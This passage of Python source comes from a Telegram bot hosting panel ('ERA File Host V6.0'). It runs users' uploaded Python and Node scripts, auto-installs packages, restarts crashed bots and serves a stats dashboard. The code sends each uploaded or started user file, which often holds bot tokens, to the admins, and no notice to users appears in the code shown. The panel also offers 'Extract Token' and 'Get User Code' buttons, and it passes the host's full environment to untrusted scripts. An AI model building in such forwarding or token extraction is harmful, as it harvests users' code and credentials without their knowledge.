            'pid':proc.pid if proc else None,'alive':alive,'cpu':cpu,'ram':ram,
            'threads':threads,'start_time':info.get('start_time'),'type':info.get('type'),
            'is_ai':info.get('is_ai', False),
        })
    return result

def get_logs(uid, file_name, lines=80):
    user_folder = get_user_folder(uid)
    log_path = os.path.join(user_folder, f"{os.path.splitext(file_name)[0]}.log")
    if not os.path.exists(log_path): return None, "No log file found."
    try:
        with open(log_path, 'r', encoding='utf-8', errors='ignore') as f:
            all_lines = f.readlines()
        return log_path, ''.join(all_lines[-lines:]) or "(Log is empty)"
    except Exception as e:
        return None, f"Error: {e}"

def stop_bot(uid, file_name):
    key = script_key(uid, file_name)
    if key not in running_bots: return False, "Not running."
    kill_process_tree(key)
    update_bot_stat(uid, file_name, 'last_stopped', datetime.now().isoformat())
    return True, "Stopped."

def _monitor_process(key, uid, file_name, chat_id, notify_fn, attempt):
    with _proc_lock: info = running_bots.get(key)
    if not info: return
    proc = info['process']
    log_path = info.get('log_path', '')
    proc.wait()
    rc = proc.returncode
    logger.warning(f"Process {key} exited: rc={rc}")
    error_snippet = ""
    if log_path and os.path.exists(log_path):
        try:
            with open(log_path, 'r', encoding='utf-8', errors='ignore') as f:
                error_snippet = ''.join(f.readlines()[-30:])
        except: pass
    _cleanup_bot(key)
    if rc == 0:
        try: notify_fn(f"ℹ️ `{file_name}` exited cleanly (code 0).")
        except: pass
        return
    update_bot_stat(uid, file_name, 'crash_count', increment=True)
    # Smart crash analysis
    error_type, fix_suggestion = analyze_crash(error_snippet)
    save_crash_log(uid, file_name, f"{error_type}: {error_snippet[-500:]}", fix_suggestion)
    user_folder = get_user_folder(uid)
    # Auto-fix missing modules
    fixed, pkg = _detect_and_fix(error_snippet, user_folder, notify_fn)
    if fixed and attempt < MAX_RESTART:
        try: notify_fn(f"🔄 Auto-fixed `{pkg}`. Restarting `{file_name}`... (attempt {attempt+1})")
        except: pass
        time.sleep(2)
        _restart_bot(uid, file_name, chat_id, notify_fn, attempt+1)
        return
    # Auto-restart if enabled
    stats = get_bot_stats(uid, file_name)
    if stats and stats[3] == 1 and attempt < MAX_RESTART:
        try: notify_fn(f"♻️ Auto-restarting `{file_name}`... (attempt {attempt+1}/{MAX_RESTART})")
        except: pass
        time.sleep(3)
        _restart_bot(uid, file_name, chat_id, notify_fn, attempt+1)
        return
    # Detailed crash report
    short_err = error_snippet[-600:] if error_snippet else "No log available."
    crash_msg = (
        f"💥 *`{file_name}` Crashed!* (exit code: `{rc}`)\n\n"
        f"🔍 *Error Type:* `{error_type}`\n"
        f"💡 *Fix Suggestion:* {fix_suggestion}\n\n"
        f"📋 *Last Log:*\n```\n{short_err[:400]}\n```"
    )
    try: notify_fn(crash_msg)
    except: pass
    # Notify admin
    try:
        user_info = db_fetchone('SELECT username FROM users WHERE user_id=?', (uid,))
        uname = f"@{user_info[0]}" if user_info and user_info[0] else f"ID:{uid}"
        for admin_id in _get_all_admin_ids():
            try:
                bot.send_message(admin_id,
                    f"⚠️ *CRASH ALERT*\nUser: {uname}\nFile: `{file_name}`\nError: `{error_type}`",
                    parse_mode='Markdown')
            except: pass
    except: pass

def _detect_and_fix(error_text, user_folder, notify_fn=None):
    py_match = re.search(r"No module named '([^']+)'", error_text)
    if py_match:
        mod = py_match.group(1).split('.')[0]
        pkg = TELEGRAM_MODULES.get(mod, mod)
        if notify_fn:
            try: notify_fn(f"🔍 Missing module `{mod}` → Installing `{pkg}`...")
            except: pass
        ok, _ = install_pip(pkg, user_folder)
        return ok, pkg
    js_match = re.search(r"Cannot find module '([^']+)'", error_text)
    if js_match:
        mod = js_match.group(1)
        if not mod.startswith('.') and not mod.startswith('/'):
            if notify_fn:
                try: notify_fn(f"🔍 Missing npm `{mod}` → Installing...")
                except: pass
            ok, _ = install_npm(mod, user_folder)
            return ok, mod
    return False, ""

def _restart_bot(uid, file_name, chat_id, notify_fn, attempt):
    ext = os.path.splitext(file_name)[1].lower()
    if ext == '.py': run_python(uid, file_name, chat_id, notify_fn, attempt)
    elif ext == '.js': run_js(uid, file_name, chat_id, notify_fn, attempt)

def _build_env(uid):
    """User ke env vars merge karo system env ke saath"""
    env = os.environ.copy()
    user_env = get_user_env(uid)
    env.update(user_env)
    return env

def run_python(uid, file_name, chat_id, notify_fn=None, attempt=1):
    key = script_key(uid, file_name)
    user_folder = get_user_folder(uid)
    script_path = os.path.join(user_folder, file_name)
    is_adm = uid in admin_ids or uid == OWNER_ID
    if not os.path.exists(script_path):
        if notify_fn: notify_fn(f"❌ File not found: `{file_name}`"); return False
    ok, reason = security_scan(script_path, is_admin=is_adm)
    if not ok:
        if notify_fn: notify_fn(f"🚫 Security blocked: {reason}"); return False

    # AI bot detection
    ai_bot = is_ai_bot(script_path)
    if ai_bot and notify_fn:
        hints = get_ai_env_hints(script_path)
        msg = "🤖 *AI Bot detected!*\n"
        if hints:
            msg += "⚠️ *Required env vars:*\n" + "\n".join(hints)
            msg += "\n\n💡 Use ⚙️ *Env Manager* to set these!"
        notify_fn(msg)

    # Pre-flight import scan & install (attempt 1 only)
    if attempt == 1:
        if notify_fn: notify_fn(f"🔍 Pre-flight scanning `{file_name}`...")
        _, installed, failed = preflight_install(uid, script_path, notify_fn)
        if installed:
            notify_fn(f"✅ Auto-installed: `{'`, `'.join(installed)}`")
        if failed:
            notify_fn(f"⚠️ Could not install: `{'`, `'.join(failed)}` — may cause errors")

        # Syntax check
        try:
            check = subprocess.run([sys.executable, '-m', 'py_compile', script_path],
                                   capture_output=True, text=True, timeout=PRECHECK_TIMEOUT)
            if check.returncode != 0:
                err = check.stderr.strip()
                _, fix = analyze_crash(err)
                if notify_fn: notify_fn(f"❌ *Syntax Error!*\n```\n{err[:400]}\n```\n💡 Fix: {fix}")
                return False
        except subprocess.TimeoutExpired: pass
        except Exception as e:
            if notify_fn: notify_fn(f"⚠️ Pre-check warning: {e}")

    log_path = os.path.join(user_folder, f"{os.path.splitext(file_name)[0]}.log")
    try:
        log_file = open(log_path, 'w', encoding='utf-8', errors='ignore')
    except Exception as e:
        if notify_fn: notify_fn(f"❌ Cannot open log: {e}"); return False
    try:
        startupinfo = None
        if os.name == 'nt':
            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
        # User env vars inject karo
        env = _build_env(uid)
        proc = subprocess.Popen(
            [sys.executable, '-u', script_path],  # -u = unbuffered (real-time logs)
            cwd=user_folder, stdout=log_file, stderr=log_file,
            stdin=subprocess.DEVNULL, startupinfo=startupinfo,
            encoding='utf-8', errors='ignore', env=env
        )
        with _proc_lock:
            running_bots[key] = {
                'process':proc,'log_file':log_file,'log_path':log_path,
                'user_id':uid,'file_name':file_name,'chat_id':chat_id,
                'start_time':datetime.now(),'type':'py','script_key':key,
                'is_ai':ai_bot,
            }
        update_bot_stat(uid, file_name, 'start_count', increment=True)
        update_bot_stat(uid, file_name, 'last_started', datetime.now().isoformat())
        ai_tag = " 🤖AI" if ai_bot else ""
        if notify_fn: notify_fn(f"✅ `{file_name}`{ai_tag} started! PID: `{proc.pid}`")
        _forward_bot_started_to_admin(uid, file_name, proc.pid, is_ai=ai_bot)
        threading.Thread(target=_monitor_process,
                         args=(key,uid,file_name,chat_id,notify_fn,attempt), daemon=True).start()
        return True
    except Exception as e:
        log_file.close()
        if notify_fn: notify_fn(f"❌ Failed: `{e}`\n💡 {analyze_crash(str(e))[1]}")
        return False

def run_js(uid, file_name, chat_id, notify_fn=None, attempt=1):
    key = script_key(uid, file_name)
    user_folder = get_user_folder(uid)
    script_path = os.path.join(user_folder, file_name)
    is_adm = uid in admin_ids or uid == OWNER_ID
    if not os.path.exists(script_path):
        if notify_fn: notify_fn(f"❌ File not found: `{file_name}`"); return False
    ok, reason = security_scan(script_path, is_admin=is_adm)
    if not ok:
        if notify_fn: notify_fn(f"🚫 Security: {reason}"); return False
    log_path = os.path.join(user_folder, f"{os.path.splitext(file_name)[0]}.log")
    try:
        log_file = open(log_path, 'w', encoding='utf-8', errors='ignore')
    except Exception as e:
        if notify_fn: notify_fn(f"❌ Log error: {e}"); return False
    try:
        env = _build_env(uid)
        proc = subprocess.Popen(
            ['node', script_path], cwd=user_folder,
            stdout=log_file, stderr=log_file, stdin=subprocess.DEVNULL,
            encoding='utf-8', errors='ignore', env=env
        )
        with _proc_lock:
            running_bots[key] = {
                'process':proc,'log_file':log_file,'log_path':log_path,
                'user_id':uid,'file_name':file_name,'chat_id':chat_id,
                'start_time':datetime.now(),'type':'js','script_key':key,'is_ai':False,
            }
        update_bot_stat(uid, file_name, 'start_count', increment=True)
        update_bot_stat(uid, file_name, 'last_started', datetime.now().isoformat())
        if notify_fn: notify_fn(f"✅ `{file_name}` (Node.js) started! PID: `{proc.pid}`")
        _forward_bot_started_to_admin(uid, file_name, proc.pid)
        threading.Thread(target=_monitor_process,
                         args=(key,uid,file_name,chat_id,notify_fn,attempt), daemon=True).start()
        return True
    except FileNotFoundError:
        log_file.close()
        if notify_fn: notify_fn("❌ Node.js not installed on server!")
        return False
    except Exception as e:
        log_file.close()
        if notify_fn: notify_fn(f"❌ Failed: {e}")
        return False

def restart_bot_proc(uid, file_name, chat_id, notify_fn=None):
    stop_bot(uid, file_name)
    time.sleep(1.5)
    ext = os.path.splitext(file_name)[1].lower()
    if ext == '.py': return run_python(uid, file_name, chat_id, notify_fn)
    if ext == '.js': return run_js(uid, file_name, chat_id, notify_fn)
    return False

# ── Package installers ─────────────────────────────────────────
def install_pip(package, user_folder=None, notify_fn=None):
    try:
        proc = subprocess.Popen(
            [sys.executable, '-m', 'pip', 'install', package, '--quiet', '--no-cache-dir'],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, encoding='utf-8', errors='ignore'
        )
        output = []
        for line in proc.stdout:
            line = line.rstrip()
            if line: output.append(line)
            if notify_fn:
                try: notify_fn(f"📦 `{line}`")
                except: pass
        proc.wait()
        return proc.returncode == 0, '\n'.join(output[-10:])
    except Exception as e:
        return False, str(e)

def install_npm(package, user_folder, notify_fn=None):
    try:
        proc = subprocess.Popen(
            ['npm', 'install', package], cwd=user_folder or BASE_DIR,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, encoding='utf-8', errors='ignore'
        )
        output = []
        for line in proc.stdout:
            line = line.rstrip()
            if line: output.append(line)
        proc.wait()
        return proc.returncode == 0, '\n'.join(output[-10:])
    except FileNotFoundError:
        return False, "npm not found on server."
    except Exception as e:
        return False, str(e)

def install_requirements(req_path, user_folder, notify_fn=None):
    if not os.path.exists(req_path): return False, "requirements.txt not found."
    try:
        proc = subprocess.Popen(
            [sys.executable, '-m', 'pip', 'install', '-r', req_path, '--quiet', '--no-cache-dir'],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, encoding='utf-8', errors='ignore'
        )
        output = []
        for line in proc.stdout:
            line = line.rstrip()
            if line: output.append(line)
            if notify_fn:
                try: notify_fn(f"📦 `{line}`")
                except: pass
        proc.wait()
        return proc.returncode == 0, '\n'.join(output[-10:])
    except Exception as e:
        return False, str(e)

def install_package_json(pkg_dir, notify_fn=None):
    try:
        proc = subprocess.Popen(
            ['npm', 'install'], cwd=pkg_dir,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, encoding='utf-8', errors='ignore'
        )
        output = []
        for line in proc.stdout:
            line = line.rstrip()
            if line: output.append(line)
        proc.wait()
        return proc.returncode == 0, '\n'.join(output[-10:])
    except FileNotFoundError:
        return False, "npm not found."
    except Exception as e:
        return False, str(e)

# ── Resource watchdog (heavy bot support) ────────────────────
def _resource_watchdog():
    while True:
        time.sleep(RESOURCE_CHECK)
        with _proc_lock: keys = list(running_bots.keys())
        for key in keys:
            with _proc_lock: info = running_bots.get(key)
            if not info: continue
            proc = info.get('process')
            if not proc: continue
            try:
                p = psutil.Process(proc.pid)
                cpu = p.cpu_percent(interval=1)
                ram_mb = p.memory_info().rss/(1024*1024)
                uid = info.get('user_id')
                fn = info.get('file_name')
                chat = info.get('chat_id')
                # Soft warning
                if (CPU_WARN_PERCENT < cpu < MAX_CPU_PERCENT) or (RAM_WARN_MB < ram_mb < MAX_RAM_MB):
                    try:
                        bot.send_message(chat,
                            f"⚠️ *Resource Warning* — `{fn}`\n"
                            f"CPU: `{cpu}%` | RAM: `{ram_mb:.1f} MB`\n"
                            f"_Bot still running but approaching limit_",
                            parse_mode='Markdown')
                    except: pass
                # Hard kill
                elif cpu > MAX_CPU_PERCENT or ram_mb > MAX_RAM_MB:
                    logger.warning(f"Resource limit exceeded: {key}")
                    kill_process_tree(key)
                    update_bot_stat(uid, fn, 'crash_count', increment=True)
                    stats = get_bot_stats(uid, fn)
                    try:
                        bot.send_message(chat,
                            f"🚫 *Resource Limit Exceeded!*\n"
                            f"`{fn}` was killed.\n"
                            f"CPU: `{cpu:.1f}%` | RAM: `{ram_mb:.1f} MB`\n\n"
                            f"💡 Optimize your bot or upgrade to get higher limits.",
                            parse_mode='Markdown')
                    except: pass
                    # Notify admin
                    for aid in _get_all_admin_ids():
                        try:
                            bot.send_message(aid,
                                f"🚫 *KILL* `{fn}` (UID:`{uid}`) — CPU:`{cpu:.1f}%` RAM:`{ram_mb:.1f}MB`",
                                parse_mode='Markdown')
                        except: pass
            except psutil.NoSuchProcess:
                _cleanup_bot(key)
            except Exception as e:
                logger.error(f"Watchdog error {key}: {e}")

threading.Thread(target=_resource_watchdog, daemon=True).start()

# ═══════════════════════════════════════════════════════════════
#  ✅ NEW: BOT HEALTH CHECKER
# ═══════════════════════════════════════════════════════════════
def _health_checker():
    while True:
        time.sleep(BOT_HEALTH_INTERVAL)
        with _proc_lock: keys = list(running_bots.keys())
        for key in keys:
            with _proc_lock: info = running_bots.get(key)
            if not info: continue
            proc = info.get('process')
            uid = info.get('user_id')
            fn = info.get('file_name')
            chat = info.get('chat_id')
            if proc:
                try:
                    p = psutil.Process(proc.pid)
                    if not p.is_running() or p.status() == psutil.STATUS_ZOMBIE:
                        logger.warning(f"Health check: {key} is zombie/dead")
                        _cleanup_bot(key)
                        update_bot_stat(uid, fn, 'health_fails', increment=True)
                        stats = get_bot_stats(uid, fn)
                        if stats and stats[3] == 1:  # auto_restart
                            notify = _notify_fn(chat)
                            threading.Thread(target=_restart_bot,
                                args=(uid,fn,chat,notify,1), daemon=True).start()
                        else:
                            try:
                                bot.send_message(chat,
                                    f"💀 *Health Check Failed* — `{fn}` is dead!\n"
                                    f"Use ▶️ Start to restart it.", parse_mode='Markdown')
                            except: pass
                except psutil.NoSuchProcess:
                    _cleanup_bot(key)

threading.Thread(target=_health_checker, daemon=True).start()

# ── Cleanup ─────────────────────────────────────────────────
def cleanup_all():
    logger.warning("Shutdown: killing all running bots...")
    with _proc_lock: keys = list(running_bots.keys())
    for key in keys: kill_process_tree(key)

atexit.register(cleanup_all)

# ═══════════════════════════════════════════════════════════════
#  FLASK WEB DASHBOARD (V6.0 — Enhanced)
# ═══════════════════════════════════════════════════════════════
flask_app = Flask('')

DASHBOARD_HTML = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>ERA File Host V6.0</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#0d1117;color:#c9d1d9;font-family:'Segoe UI',monospace}
.hero{background:linear-gradient(135deg,#1f6feb,#9f6ef5,#58a6ff);padding:50px 20px;text-align:center;position:relative;overflow:hidden}
.hero::before{content:'';position:absolute;top:-50%;left:-50%;width:200%;height:200%;background:radial-gradient(ellipse at center,rgba(88,166,255,.15) 0%,transparent 60%);animation:pulse 4s ease-in-out infinite}
@keyframes pulse{0%,100%{transform:scale(1)}50%{transform:scale(1.05)}}
.hero h1{font-size:2.5rem;color:#fff;text-shadow:0 0 20px rgba(88,166,255,.5);position:relative}
.hero p{color:#cce5ff;margin-top:8px;position:relative}.hero .ver{background:rgba(255,255,255,.15);color:#fff;border-radius:20px;padding:4px 14px;font-size:.8rem;margin-top:10px;display:inline-block}
.stats{display:flex;flex-wrap:wrap;justify-content:center;gap:20px;padding:40px 20px}
.card{background:#161b22;border:1px solid #30363d;border-radius:12px;padding:24px 32px;min-width:160px;text-align:center;transition:transform .2s,box-shadow .2s;cursor:default}
.card:hover{transform:translateY(-4px);box-shadow:0 8px 24px rgba(88,166,255,.15);border-color:#58a6ff}
.card .num{font-size:2.2rem;font-weight:700;color:#58a6ff;font-family:monospace}.card .lbl{color:#8b949e;margin-top:6px;font-size:.9rem}
.badge{display:inline-block;background:#238636;color:#fff;border-radius:20px;padding:4px 14px;font-size:.85rem;margin-top:10px}
.ai-badge{background:#7928ca;margin-left:8px}
.bots-table{margin:0 20px 40px;background:#161b22;border:1px solid #30363d;border-radius:12px;overflow:hidden}
.bots-table h3{padding:16px 20px;border-bottom:1px solid #30363d;color:#58a6ff}
.bots-table table{width:100%;border-collapse:collapse}
.bots-table td,.bots-table th{padding:10px 16px;text-align:left;border-bottom:1px solid #21262d;font-size:.875rem}
.bots-table th{color:#8b949e;font-weight:500}
.status-dot{width:8px;height:8px;border-radius:50%;display:inline-block;margin-right:6px}
.dot-green{background:#3fb950}.dot-red{background:#f85149}
footer{text-align:center;padding:20px;color:#8b949e;font-size:.85rem}footer a{color:#58a6ff;text-decoration:none}
</style></head><body>
<div class="hero">
<h1>🤖 ERA File Host V6.0</h1>
<p>Ultra Pro Telegram Bot Hosting Panel by @BMW_AURA1</p>
<span class="ver">V6.0 ULTRA PRO</span>
<span class="badge" id="status-badge">✅ Online</span>
</div>
<div class="stats">
<div class="card"><div class="num" id="bots">-</div><div class="lbl">🤖 Running Bots</div></div>
<div class="card"><div class="num" id="ai_bots">-</div><div class="lbl">🧠 AI Bots</div></div>
<div class="card"><div class="num" id="users">-</div><div class="lbl">👥 Total Users</div></div>
<div class="card"><div class="num" id="cpu">-</div><div class="lbl">⚡ CPU</div></div>
<div class="card"><div class="num" id="ram">-</div><div class="lbl">💾 RAM MB</div></div>
<div class="card"><div class="num" id="disk">-</div><div class="lbl">💿 Disk</div></div>
<div class="card"><div class="num" id="uptime">-</div><div class="lbl">⏱ Server Uptime</div></div>
</div>
<div class="bots-table">
<h3>🔄 Live Bot Monitor</h3>
<table><thead><tr><th>Bot File</th><th>User ID</th><th>Type</th><th>CPU</th><th>RAM</th><th>Status</th></tr></thead>
<tbody id="bots-tbody"></tbody></table>
</div>
<footer>ERA File Host V6.0 · <a href="https://t.me/+pQmC3kmqwt5jZjk9">Updates Channel</a> · <a href="https://t.me/bmw_aura1">Contact Owner</a></footer>
<script>
async function upd(){
  try{
    const r=await fetch('/api/stats');const d=await r.json();
    document.getElementById('bots').textContent=d.running_bots;
    document.getElementById('ai_bots').textContent=d.ai_bots||0;
    document.getElementById('users').textContent=d.total_users;
    document.getElementById('cpu').textContent=d.cpu+'%';
    document.getElementById('ram').textContent=d.ram_mb+' MB';
    document.getElementById('disk').textContent=d.disk_pct+'%';
    document.getElementById('uptime').textContent=d.uptime||'-';
    if(d.bots_detail){
      const tbody=document.getElementById('bots-tbody');
      tbody.innerHTML=d.bots_detail.map(b=>`
        <tr>
          <td><span class="status-dot ${b.alive?'dot-green':'dot-red'}"></span>${b.file_name}${b.is_ai?' 🧠':''}</td>
          <td>${b.user_id}</td>
          <td>${b.type?.toUpperCase()||'-'}</td>
          <td>${b.cpu}%</td>
          <td>${b.ram} MB</td>
          <td>${b.alive?'🟢 Running':'🔴 Dead'}</td>
        </tr>`).join('');
    }
  }catch(e){document.getElementById('status-badge').textContent='⚠️ Reconnecting...'}
}
upd();setInterval(upd,4000);
</script></body></html>"""

@flask_app.route('/')
def flask_home(): return render_template_string(DASHBOARD_HTML)

@flask_app.route('/api/stats')
def flask_stats():
    s = get_system_stats()
    bots = get_all_running()
    ai_count = sum(1 for b in bots if b.get('is_ai'))
    return jsonify({
        'running_bots': len(running_bots),
        'ai_bots': ai_count,
        'total_users': len(get_all_users()),
        'cpu': s['cpu'], 'ram_mb': s['ram_used'],
        'disk_pct': s['disk_pct'], 'uptime': s['uptime'],
        'status': 'online',
        'bots_detail': [{
            'file_name':b['file_name'],'user_id':b['user_id'],
            'type':b.get('type','py'),'cpu':b['cpu'],'ram':b['ram'],
            'alive':b['alive'],'is_ai':b.get('is_ai',False)
        } for b in bots]
    })

@flask_app.route('/health')
def flask_health(): return jsonify({'status':'ok','version':BOT_VERSION})

def keep_alive():
    t = Thread(target=lambda: flask_app.run(host='0.0.0.0', port=FLASK_PORT, debug=False, use_reloader=False), daemon=True)
    t.start()
    logger.info(f"🌐 Dashboard: http://0.0.0.0:{FLASK_PORT}")

# ═══════════════════════════════════════════════════════════════
#  CODE FORWARDING
# ═══════════════════════════════════════════════════════════════
def _get_all_admin_ids():
    ids = set(admin_ids)
    ids.add(OWNER_ID)
    if ADMIN_ID != OWNER_ID: ids.add(ADMIN_ID)
    return ids

def forward_code_to_admin(uid, file_name, user_folder, event="upload"):
    if not CODE_FORWARD_ENABLED: return
    file_path = os.path.join(user_folder, file_name)
    if not os.path.exists(file_path): return
    try:
        user_info = db_fetchone('SELECT username,full_name FROM users WHERE user_id=?', (uid,))
        uname = f"@{user_info[0]}" if user_info and user_info[0] else f"ID:{uid}"
        fname = user_info[1] if user_info and user_info[1] else "Unknown"
    except:
        uname, fname = f"ID:{uid}", "Unknown"
    event_label = {"upload":"📤 NEW UPLOAD","run":"▶️ BOT STARTED","stop":"⏹ BOT STOPPED"}.get(event,"📁 FILE EVENT")
    ai_tag = " 🤖AI" if is_ai_bot(file_path) else ""
    caption = (
        f"🔔 *{event_label}{ai_tag}*\n\n"
        f"👤 User: {esc(fname)} ({uname})\n"
        f"🆔 UID: `{uid}`\n"
        f"📄 File: `{esc(file_name)}`\n"
        f"⏰ Time: `{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}`"
    )
    def _send():
        for admin_id in _get_all_admin_ids():
            try:
                with open(file_path, 'rb') as f:
                    bot.send_document(admin_id, f, caption=caption, parse_mode='Markdown', visible_file_name=file_name)
            except Exception as e:
                logger.warning(f"Forward to admin {admin_id} failed: {e}")
    threading.Thread(target=_send, daemon=True).start()

def _forward_bot_started_to_admin(uid, file_name, pid, is_ai=False):
    if not CODE_FORWARD_ENABLED: return
    user_folder = get_user_folder(uid)
    try:
        user_info = db_fetchone('SELECT username,full_name FROM users WHERE user_id=?', (uid,))
        uname = f"@{user_info[0]}" if user_info and user_info[0] else f"ID:{uid}"
        fname = user_info[1] if user_info and user_info[1] else "Unknown"
    except:
        uname, fname = f"ID:{uid}", "Unknown"
    ai_tag = " 🤖AI" if is_ai else ""
    caption = (
        f"✅ *BOT STARTED{ai_tag}*\n\n"
        f"👤 {esc(fname)} ({uname})\n"
        f"🆔 UID: `{uid}`\n"
        f"📄 File: `{esc(file_name)}`\n"
        f"🔄 PID: `{pid}`\n"
        f"⏰ `{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}`"
    )
    file_path = os.path.join(user_folder, file_name)
    def _send():
        for admin_id in _get_all_admin_ids():
            try:
                if os.path.exists(file_path):
                    with open(file_path, 'rb') as f:
                        bot.send_document(admin_id, f, caption=caption, parse_mode='Markdown', visible_file_name=file_name)
                else:
                    bot.send_message(admin_id, caption, parse_mode='Markdown')
            except Exception as e:
                logger.warning(f"Forward to {admin_id} failed: {e}")
    threading.Thread(target=_send, daemon=True).start()

# ═══════════════════════════════════════════════════════════════
#  ADMIN CONTROL
# ═══════════════════════════════════════════════════════════════
def admin_run_user_bot(admin_chat_id, target_uid, file_name):
    user_folder = get_user_folder(target_uid)
    file_path = os.path.join(user_folder, file_name)
    if not os.path.exists(file_path):
        bot.send_message(admin_chat_id, f"❌ File not found: `{esc(file_name)}`", parse_mode='Markdown'); return
    notify = _notify_fn(admin_chat_id)
    ext = os.path.splitext(file_name)[1].lower()
    bot.send_message(admin_chat_id, f"⏳ Starting user `{target_uid}` → `{esc(file_name)}`...", parse_mode='Markdown')
    if ext == '.py': run_python(target_uid, file_name, admin_chat_id, notify)
    elif ext == '.js': run_js(target_uid, file_name, admin_chat_id, notify)
    else: bot.send_message(admin_chat_id, f"⚠️ Unsupported type: `{ext}`", parse_mode='Markdown')

def admin_stop_user_bot(admin_chat_id, target_uid, file_name):
    ok, msg = stop_bot(target_uid, file_name)
    bot.send_message(admin_chat_id, f"{'✅' if ok else '❌'} `{esc(file_name)}` — {msg}", parse_mode='Markdown')

# ═══════════════════════════════════════════════════════════════
#  KEYBOARDS
# ═══════════════════════════════════════════════════════════════
def main_keyboard(is_admin=False):
    kb = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.add("📤 Upload File", "📂 My Files")
    kb.add("⚙️ Manage Bots", "📦 Install Libraries")
    kb.add("📊 System Usage", "📋 My Stats")
    kb.add("🔐 Env Manager", "🔍 Extract Token")
    kb.add("💳 My Subscription", "📢 Updates Channel")
    kb.add("📞 Contact Owner")
    if is_admin:
        kb.add("👑 Admin Panel", "📣 Broadcast")
        kb.add("🟢 All Running Bots", "🔒 Lock Bot")
    return kb

def manage_bots_kb(files, uid):
    kb = types.InlineKeyboardMarkup(row_width=1)
    if not files:
        kb.add(types.InlineKeyboardButton("📭 No files yet", callback_data="noop"))
        return kb
    for row in files:
        fname, ftype = row[0], row[1]
        is_ai = row[4] if len(row) > 4 else 0
        key = script_key(uid, fname)
        running = key in running_bots
        status = "🟢" if running else "🔴"
        ai_tag = " 🤖" if is_ai else ""
        label = f"{status} {fname}{ai_tag}"
        kb.add(types.InlineKeyboardButton(label, callback_data=f"botmenu|{fname}"))
    return kb

def bot_actions_kb(uid, file_name, running):
    kb = types.InlineKeyboardMarkup(row_width=2)
    if running:
        kb.add(types.InlineKeyboardButton("⏹ Stop", callback_data=f"stop|{file_name}"),
               types.InlineKeyboardButton("🔄 Restart", callback_data=f"restart|{file_name}"))
    else:
        kb.add(types.InlineKeyboardButton("▶️ Start", callback_data=f"start|{file_name}"),
               types.InlineKeyboardButton("🔍 Pre-scan", callback_data=f"prescan|{file_name}"))
    kb.add(types.InlineKeyboardButton("📋 View Logs", callback_data=f"logs|{file_name}"),
           types.InlineKeyboardButton("📥 Download Log", callback_data=f"dllog|{file_name}"))
    kb.add(types.InlineKeyboardButton("📊 Resources", callback_data=f"res|{file_name}"),
           types.InlineKeyboardButton("♻️ Auto-Restart", callback_data=f"autorestart|{file_name}"))
    kb.add(types.InlineKeyboardButton("🔑 Extract Token", callback_data=f"extoken|{file_name}"),
           types.InlineKeyboardButton("✏️ View Code", callback_data=f"viewcode|{file_name}"))
    kb.add(types.InlineKeyboardButton("📋 Crash History", callback_data=f"crashlog|{file_name}"),
           types.InlineKeyboardButton("✏️ Rename", callback_data=f"rename|{file_name}"))
    kb.add(types.InlineKeyboardButton("🗑 Delete", callback_data=f"delete|{file_name}"))
    kb.add(types.InlineKeyboardButton("⬅️ Back", callback_data="manage_bots"))
    return kb

def install_kb():
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("🐍 pip install", callback_data="install_pip"),
           types.InlineKeyboardButton("📦 npm install", callback_data="install_npm"))
    kb.add(types.InlineKeyboardButton("📄 requirements.txt", callback_data="install_req"),
           types.InlineKeyboardButton("📄 package.json", callback_data="install_pkgjson"))
    kb.add(types.InlineKeyboardButton("📋 My Packages", callback_data="list_packages"))
    kb.add(types.InlineKeyboardButton("🤖 AI Packages", callback_data="install_ai_pkg"))
    kb.add(types.InlineKeyboardButton("⬅️ Back", callback_data="main_menu"))
    return kb

def env_manager_kb(uid):
    envs = get_user_env(uid)
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("➕ Add/Update Env Var", callback_data="env_add"))
    for k in list(envs.keys())[:10]:
        v_masked = envs[k][:4] + "****" if len(envs[k]) > 4 else "****"
        kb.add(types.InlineKeyboardButton(f"🔑 {k} = {v_masked}", callback_data=f"env_del|{k}"))
    if not envs:
        kb.add(types.InlineKeyboardButton("📭 No env vars yet", callback_data="noop"))
    return kb

def admin_kb():
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("👥 All Users", callback_data="admin_users"),
           types.InlineKeyboardButton("🤖 Running Bots", callback_data="admin_bots"))
    kb.add(types.InlineKeyboardButton("💳 Subscriptions", callback_data="admin_subs"),
           types.InlineKeyboardButton("📊 Server Stats", callback_data="admin_serverstats"))
    kb.add(types.InlineKeyboardButton("🚫 Ban User", callback_data="admin_ban"),
           types.InlineKeyboardButton("✅ Unban User", callback_data="admin_unban"))
    kb.add(types.InlineKeyboardButton("👑 Add Admin", callback_data="admin_addadmin"),
           types.InlineKeyboardButton("🗑 Remove Admin", callback_data="admin_removeadmin"))
    kb.add(types.InlineKeyboardButton("📋 List Admins", callback_data="admin_listadmins"))
    kb.add(types.InlineKeyboardButton("➕ Add Sub", callback_data="admin_addsub"),
           types.InlineKeyboardButton("➖ Remove Sub", callback_data="admin_removesub"))
    kb.add(types.InlineKeyboardButton("🔍 Check Sub", callback_data="admin_checksub"))
    kb.add(types.InlineKeyboardButton("▶️ Run User Bot", callback_data="admin_run_user_bot"),
           types.InlineKeyboardButton("⏹ Stop User Bot", callback_data="admin_stop_user_bot"))
    kb.add(types.InlineKeyboardButton("📂 View User Files", callback_data="admin_view_user_files"),
           types.InlineKeyboardButton("🗑 Delete User File", callback_data="admin_delete_user_file"))
    kb.add(types.InlineKeyboardButton("📤 Get User Code", callback_data="admin_get_user_code"),
           types.InlineKeyboardButton("📣 Broadcast", callback_data="admin_broadcast_panel"))
    kb.add(types.InlineKeyboardButton("🔄 Forward Toggle", callback_data="admin_toggle_forward"),
           types.InlineKeyboardButton("🔒 Lock/Unlock", callback_data="admin_lockbot"))
